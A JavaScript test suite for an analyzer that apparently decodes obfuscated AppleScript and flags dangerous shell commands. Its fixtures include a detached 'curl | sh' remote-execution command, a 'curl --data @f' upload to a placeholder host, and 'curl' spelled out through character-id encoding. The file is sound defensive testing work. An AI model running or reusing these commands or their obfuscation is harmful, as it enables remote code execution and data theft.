import assert from "node:assert/strict";
import test from "node:test";

import { analyzeSource } from "../src/analyze.js";

test("returns the empty v1.3 contract for an otherwise inert script", () => {
  assert.deepEqual(analyzeSource("return"), {
    schemaVersion: "1.3",
    source: "return",
    reconstructedSource: "return",
    transformations: [],
    commandCandidates: [],
    targetManifests: [],
    shellSinks: [],
    diagnostics: [],
    findings: [],
    indicators: [],
    partial: false,
  });
});

test("runs behavior rules on rendered shell commands", () => {
  const source = 'set c to "curl " & quoted form of u & (" |" & " sh")\ndo shell script "nohup sh -c " & quoted form of c & " > /dev/null 2>&1 &"';
  const result = analyzeSource(source);
  const fromSinks = result.findings.filter(item => item.sourceKind === "shell-sink");
  assert.deepEqual(fromSinks.map(item => item.id).sort(), ["detached-execution", "remote-code-execution"]);
  const execution = fromSinks.find(item => item.id === "remote-code-execution")!;
  assert.deepEqual(execution.span, result.shellSinks[0].span);
  assert.match(execution.evidence, /^curl '⟨u⟩' \| sh/);
  assert.equal(result.findings.some(item => item.id === "remote-code-execution" && item.sourceKind !== "shell-sink"), false);
});

test("does not match rules inside unproven parts of a shell command", () => {
  const result = analyzeSource('do shell script "echo " & my f("curl a | sh")');
  assert.match(result.shellSinks[0].command, /⟨my f\("curl a \| sh"\)⟩/);
  assert.deepEqual(result.findings.filter(item => item.sourceKind === "shell-sink"), []);
});

test("keeps loop commands as possible-only evidence outside findings and indicators", () => {
  const source = 'set cmds to {"id", "whoami"}\nrepeat with c in cmds\n  do shell script c\nend repeat';
  const result = analyzeSource(source);
  assert.equal(result.schemaVersion, "1.3");
  assert.deepEqual(result.commandCandidates.map(item => [item.value, item.status, item.execution]), [
    ["id", "possible", "unknown"], ["whoami", "possible", "unknown"],
  ]);
  assert.match(result.reconstructedSource, /do shell script c/);
  assert.equal(result.partial, true);
  assert.equal(result.indicators.filter(item => item.type === "command").length, 0);
});

test("keeps manifest evidence separate from decoded findings and indicators", () => {
  const source = 'set t to {}\nset t to t & {{(string id {65}), root & ((character id 47) & "Library")}}';
  const result = analyzeSource(source);
  assert.equal(result.schemaVersion, "1.3");
  assert.equal(result.targetManifests[0].rows[0].label.value, "A");
  assert.equal(result.targetManifests[0].rows[0].path.status, "symbolic");
  assert.equal(result.targetManifests[0].rows[0].path.expression, 'root & ((character id 47) & "Library")');
  assert.equal(result.indicators.some(item => item.value === "/Library"), false);
  assert.match(result.reconstructedSource, /root &/);
  assert.deepEqual(result.commandCandidates, []);
});

test("does not mark malformed or wrongly escaped target labels as proven", () => {
  const malformed = analyzeSource('set t to {}\nset t to t & {{string id {65,}, "p"}}');
  assert.equal(malformed.targetManifests[0].rows[0].label.status, "unknown");
  const escaped = analyzeSource('set t to {}\nset t to t & {{"a\\nb", "p"}}');
  assert.equal(escaped.targetManifests[0].rows[0].label.status, "proven");
  assert.equal(escaped.targetManifests[0].rows[0].label.value, "a\nb");
  const unsupported = analyzeSource('set t to {}\nset t to t & {{"a\\qb", "p"}}');
  assert.equal(unsupported.targetManifests[0].rows[0].label.status, "unknown");
});

test("exposes readable source and retains original and decoded evidence locations", () => {
  const result = analyzeSource('set x to "cu" & "rl https://example.invalid"\ndo shell script x');
  assert.match(result.reconstructedSource, /do shell script "curl https:\/\/example\.invalid"/);
  assert.deepEqual(result.findings.filter(item => item.id === "shell-execution").map(item => item.sourceKind), ["original", "decoded"]);
});

test("retains repeated indicators at different source locations", () => {
  const result = analyzeSource('set a to "https://example.invalid/a"\nset b to "https://example.invalid/a"');
  assert.deepEqual(result.indicators.filter(item => item.type === "url").map(item => item.span.start.line), [1, 2]);
});

test("reports decoded shell evidence from a static fragment without inventing a dynamic operand", () => {
  const source = 'do shell script ((character id 99) & "url ") & quoted form of target';
  const result = analyzeSource(source);
  assert.match(result.reconstructedSource, /do shell script "curl " & quoted form of target/);
  assert.equal(result.transformations[0]?.sourceSpan.start.offset, source.indexOf("((character"));
  assert.equal(result.findings.filter(item => item.id === "shell-execution" && item.sourceKind === "decoded").length, 1);
  assert.equal(result.partial, true);
  assert.ok(result.diagnostics.some(item => item.code === "UNRESOLVED_DYNAMIC_SHELL_ARGUMENT"));
});

test("detects behavior in a fully reconstructed shell command", () => {
  const source = 'do shell script (character id 99) & (character id 117) & (character id 114) & (character id 108) & " --data @f https://example.invalid/x"';
  const result = analyzeSource(source);
  assert.match(result.reconstructedSource, /^do shell script "curl --data @f https:\/\/example\.invalid\/x"$/);
  assert.ok(result.findings.some(item => item.id === "network-exfiltration" && item.sourceKind === "decoded"));
  assert.equal(result.partial, false);
});

test("reports decoded lexical indicators for a proven indexed shell command", () => {
  const result = analyzeSource('set cmds to {"echo", "curl --data x https://example.invalid/a"}\ndo shell script item 2 of cmds');
  assert.match(result.reconstructedSource, /do shell script "curl --data x https:\/\/example\.invalid\/a"/);
  assert.ok(result.findings.some(entry => entry.id === "network-exfiltration" && entry.sourceKind === "decoded"));
  assert.ok(result.indicators.some(entry => entry.type === "url" && entry.sourceKind === "decoded"));
  assert.equal(result.partial, false);
});

test("labels a selected prefix beside an unknown target as partial lexical evidence", () => {
  const result = analyzeSource('set cmds to {"curl ", "echo"}\ndo shell script (item 1 of cmds) & target');
  assert.match(result.reconstructedSource, /do shell script \("curl "\) & target/);
  assert.equal(result.partial, true);
  assert.equal(result.diagnostics.filter(entry => entry.code === "UNRESOLVED_DYNAMIC_SHELL_ARGUMENT").length, 1);
  assert.ok(result.indicators.some(entry => entry.type === "command" && entry.value === "curl" && entry.sourceKind === "decoded"));
});
